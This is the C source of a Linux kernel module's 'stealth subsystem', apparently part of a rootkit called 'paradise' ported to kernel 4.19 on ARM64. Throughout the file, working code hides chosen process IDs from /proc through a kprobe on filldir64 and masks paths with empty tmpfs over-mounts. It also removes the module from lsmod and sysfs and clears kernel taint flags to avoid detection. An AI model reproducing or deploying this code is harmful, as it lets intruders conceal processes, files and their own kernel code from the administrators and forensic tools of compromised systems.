// SPDX-License-Identifier: GPL-2.0
/*
 * paradise — stealth subsystem (Linux 4.19.325 ARM64)
 *
 * Port of the stealth half of the official 5.10.252 driver:
 *
 *  1. /proc/<pid> hiding: the official installs an inline hook on filldir64
 *     (hook_entry_install).  On 4.19 we do the same job from a kprobe without
 *     patching any text: the filldir64 pre-handler swaps ctx->actor for our
 *     wrapper, and the wrapper drops directory entries whose name is one of
 *     the 8 hidden pids (numeric name + DT_DIR).  The wrapper calls the real
 *     filldir64 through the pointer resolved at install time.
 *
 *  2. Path hiding: the official over-mounts an empty tmpfs on the path
 *     ("size=0,mode=0555") with path_mount().  4.19 has no path_mount; we
 *     call ksys_mount()/ksys_umount() with set_fs(KERNEL_DS), which is the
 *     exact 4.19 equivalent of what path_mount does (vfs_kern_mount +
 *     do_add_mount on a /proc/<pid> safe path).
 *
 *  3. Module hiding: unlink from the module list (/proc/modules, lsmod,
 *     /proc/kallsyms) and remove the sysfs kobject (/sys/module/<name>).
 *
 *  4. Taint masking: clear TAINT_OOT_MODULE / TAINT_UNSIGNED_MODULE in
 *     tainted_mask so both /proc/sys/kernel/tainted and print_tainted()
 *     (the "Tainted: O" banner) stay clean.
 *
 *  5. No printk anywhere.
 */
#include <linux/kernel.h>
#include <linux/module.h>
#include <linux/sched.h>
#include <linux/sched/task.h>
#include <linux/fs.h>
#include <linux/dcache.h>
#include <linux/namei.h>
#include <linux/mount.h>
#include <linux/path.h>
#include <linux/kprobes.h>
#include <linux/uaccess.h>
#include <linux/mutex.h>
#include <linux/slab.h>
#include <linux/string.h>
#include <linux/spinlock.h>
#include <linux/percpu.h>
#include <linux/workqueue.h>
#include <linux/jiffies.h>

#include "p_drv.h"

/* module_mutex is EXPORT_SYMBOL_GPL on this kernel */
extern struct mutex module_mutex;

/* umount(2) flag, from <sys/mount.h>; not exported by the kernel headers. */
#define P_MNT_DETACH		2

/* ------------------------------------------------------------------ */
/* hidden PID table + filldir64 hook                                   */
/* ------------------------------------------------------------------ */
static int p_hidden_pids[P_HIDE_PROC_MAX];
static DEFINE_SPINLOCK(p_hide_pid_lock);

static filldir_t p_filldir64_fn;
static struct kprobe p_filldir_kp;
static bool p_filldir_kp_on;

static int p_any_pid_hidden(void)
{
	int i;

	for (i = 0; i < P_HIDE_PROC_MAX; i++) {
		if (READ_ONCE(p_hidden_pids[i]))
			return 1;
	}
	return 0;
}

/* name is a decimal pid string (leading digit, no sign, <= 15 chars) */
static bool p_pid_name_hidden(const char *name, int namlen)
{
	char tmp[16];
	int i;

	if (namlen < 1 || namlen > 15)
		return false;
	for (i = 0; i < namlen; i++) {
		if (name[i] < '0' || name[i] > '9')
			return false;
	}
	memcpy(tmp, name, namlen);
	tmp[namlen] = 0;

	if (!p_any_pid_hidden())
		return false;

	for (i = 0; i < P_HIDE_PROC_MAX; i++) {
		int pid = READ_ONCE(p_hidden_pids[i]);
		char pbuf[16];
		int plen;

		if (!pid)
			continue;
		plen = snprintf(pbuf, sizeof(pbuf), "%d", pid);
		if (plen == namlen && !memcmp(pbuf, tmp, namlen))
			return true;
	}
	return false;
}

static int p_filldir64_wrap(struct dir_context *ctx, const char *name,
			    int namlen, loff_t offset, u64 ino,
			    unsigned int d_type)
{
	if (d_type == DT_DIR && p_pid_name_hidden(name, namlen))
		return 0;	/* skip the entry, keep the stream going */

	return p_filldir64_fn(ctx, name, namlen, offset, ino, d_type);
}

static int p_filldir_pre(struct kprobe *kp, struct pt_regs *regs)
{
	struct dir_context *ctx = (struct dir_context *)regs->regs[0];

	if (!ctx || !p_any_pid_hidden())
		return 0;
	/* Only swap the original filldir64; avoids re-entry cleanly. */
	if (ctx->actor != p_filldir64_fn)
		return 0;
	ctx->actor = p_filldir64_wrap;
	return 0;
}

static int p_filldir_hook_on(void)
{
	if (p_filldir_kp_on)
		return 0;
	if (!p_filldir64_fn) {
		p_filldir64_fn = (filldir_t)p_klookup_any("filldir64");
		if (!p_filldir64_fn)
			return -ENOENT;
	}
	memset(&p_filldir_kp, 0, sizeof(p_filldir_kp));
	p_filldir_kp.symbol_name = "filldir64";
	p_filldir_kp.pre_handler = p_filldir_pre;
	if (register_kprobe(&p_filldir_kp))
		return -ENOENT;
	p_filldir_kp_on = true;
	return 0;
}

static void p_filldir_hook_off(void)
{
	if (p_filldir_kp_on) {
		unregister_kprobe(&p_filldir_kp);
		p_filldir_kp_on = false;
	}
}

static void p_pid_hide(int pid)
{
	int i, free_slot = -1;
	unsigned long flags;

	spin_lock_irqsave(&p_hide_pid_lock, flags);
	for (i = 0; i < P_HIDE_PROC_MAX; i++) {
		if (p_hidden_pids[i] == pid) {
			spin_unlock_irqrestore(&p_hide_pid_lock, flags);
			return;
		}
		if (!p_hidden_pids[i] && free_slot < 0)
			free_slot = i;
	}
	if (free_slot >= 0)
		p_hidden_pids[free_slot] = pid;
	spin_unlock_irqrestore(&p_hide_pid_lock, flags);

	if (free_slot >= 0)
		p_filldir_hook_on();
}

static void p_pid_unhide(int pid)
{
	int i;
	unsigned long flags;

	spin_lock_irqsave(&p_hide_pid_lock, flags);
	for (i = 0; i < P_HIDE_PROC_MAX; i++) {
		if (p_hidden_pids[i] == pid)
			p_hidden_pids[i] = 0;
	}
	spin_unlock_irqrestore(&p_hide_pid_lock, flags);

	if (!p_any_pid_hidden())
		p_filldir_hook_off();
}

long p_h_hide_process(unsigned long arg)
{
	struct p_hide_process_req req;

	if (copy_from_user(&req, (void __user *)arg, sizeof(req)))
		return -EFAULT;
	if ((s32)req.pid < 1)
		return -EINVAL;

	if (req.enable) {
		int i, free_slot = -1;
		unsigned long flags;

		spin_lock_irqsave(&p_hide_pid_lock, flags);
		for (i = 0; i < P_HIDE_PROC_MAX; i++) {
			if (p_hidden_pids[i] == (int)req.pid) {
				spin_unlock_irqrestore(&p_hide_pid_lock, flags);
				return 0;
			}
			if (!p_hidden_pids[i] && free_slot < 0)
				free_slot = i;
		}
		spin_unlock_irqrestore(&p_hide_pid_lock, flags);
		if (free_slot < 0)
			return -ENOSPC;
		p_pid_hide((int)req.pid);
	} else {
		p_pid_unhide((int)req.pid);
	}
	return 0;
}

/* ------------------------------------------------------------------ */
/* path hiding: empty tmpfs over-mount                                  */
/* ------------------------------------------------------------------ */
typedef int (*p_ksys_mount_t)(char __user *dev, char __user *dir,
			      char __user *type, unsigned long flags,
			      void __user *data);
typedef int (*p_ksys_umount_t)(char __user *name, int flags);

static p_ksys_mount_t p_ksys_mount_fn;
static p_ksys_umount_t p_ksys_umount_fn;

static char p_hidden_paths[P_HIDE_PATH_MAX][P_HIDE_PATH_LEN];
static DEFINE_MUTEX(p_hide_path_mutex);

static int p_path_is_hidden(const char *path)
{
	int i;

	for (i = 0; i < P_HIDE_PATH_MAX; i++) {
		if (p_hidden_paths[i][0] && !strcmp(p_hidden_paths[i], path))
			return i;
	}
	return -1;
}

static int p_mount_tmpfs(const char *path)
{
	mm_segment_t old_fs;
	int ret;

	if (!p_ksys_mount_fn)
		return -ENOSYS;
	old_fs = get_fs();
	set_fs(KERNEL_DS);
	ret = p_ksys_mount_fn((char __user *)"tmpfs",
			      (char __user *)path,
			      (char __user *)"tmpfs", 0,
			      (void __user *)"size=0,mode=0555");
	set_fs(old_fs);
	return ret;
}

static int p_umount_path(const char *path)
{
	mm_segment_t old_fs;
	int ret;

	if (!p_ksys_umount_fn)
		return -ENOSYS;
	old_fs = get_fs();
	set_fs(KERNEL_DS);
	ret = p_ksys_umount_fn((char __user *)path, P_MNT_DETACH);
	set_fs(old_fs);
	return ret;
}

long p_h_hide_path(unsigned long arg)
{
	struct p_hide_path_req *req;
	int len, idx, ret = 0;

	req = kmalloc(sizeof(*req), GFP_KERNEL);
	if (!req)
		return -ENOMEM;
	if (copy_from_user(req, (void __user *)arg, sizeof(*req))) {
		kfree(req);
		return -EFAULT;
	}
	req->path[P_HIDE_PATH_LEN - 1] = 0;
	len = strnlen(req->path, P_HIDE_PATH_LEN - 1);
	if (len < 1 || req->path[0] != '/') {
		kfree(req);
		return -EINVAL;
	}

	mutex_lock(&p_hide_path_mutex);
	idx = p_path_is_hidden(req->path);
	if (req->enable) {
		if (idx < 0) {
			int i, slot = -1;

			for (i = 0; i < P_HIDE_PATH_MAX; i++) {
				if (!p_hidden_paths[i][0]) {
					slot = i;
					break;
				}
			}
			if (slot < 0) {
				ret = -ENOSPC;
			} else {
				ret = p_mount_tmpfs(req->path);
				if (!ret) {
					strncpy(p_hidden_paths[slot], req->path,
						P_HIDE_PATH_LEN - 1);
					p_hidden_paths[slot][P_HIDE_PATH_LEN - 1] = 0;
				}
			}
		}
	} else if (idx >= 0) {
		ret = p_umount_path(req->path);
		if (!ret)
			p_hidden_paths[idx][0] = 0;
	}
	mutex_unlock(&p_hide_path_mutex);

	kfree(req);
	return ret;
}

/* ------------------------------------------------------------------ */
/* module hiding + taint masking                                       */
/* ------------------------------------------------------------------ */
static void p_stealth_workfn(struct work_struct *work)
{
	struct module *m = THIS_MODULE;
	unsigned long *taint;

	mutex_lock(&module_mutex);
	list_del_init(&m->list);
	mutex_unlock(&module_mutex);

	kobject_del(&m->mkobj.kobj);

	/*
	 * Clear the out-of-tree / unsigned module taint bits so
	 * /proc/sys/kernel/tainted and the "Tainted: O" printk banner stay
	 * clean.  tainted_mask is a static data symbol: it is reachable
	 * through kallsyms_lookup_name(), not through the kprobe lookup.
	 */
	taint = (unsigned long *)p_klookup_any("tainted_mask");
	if (taint) {
		unsigned long v = READ_ONCE(*taint);

		v &= ~((1UL << TAINT_OOT_MODULE) |
		       (1UL << TAINT_UNSIGNED_MODULE));
		WRITE_ONCE(*taint, v);
	}
}

static DECLARE_DELAYED_WORK(p_stealth_work, p_stealth_workfn);

void p_stealth_init(void)
{
	p_ksys_mount_fn = (p_ksys_mount_t)p_klookup_any("ksys_mount");
	p_ksys_umount_fn = (p_ksys_umount_t)p_klookup_any("ksys_umount");
	schedule_delayed_work(&p_stealth_work, msecs_to_jiffies(300));
}

void p_stealth_exit(void)
{
	int i;

	cancel_delayed_work_sync(&p_stealth_work);
	p_filldir_hook_off();

	mutex_lock(&p_hide_path_mutex);
	for (i = 0; i < P_HIDE_PATH_MAX; i++) {
		if (p_hidden_paths[i][0]) {
			p_umount_path(p_hidden_paths[i]);
			p_hidden_paths[i][0] = 0;
		}
	}
	mutex_unlock(&p_hide_path_mutex);
}
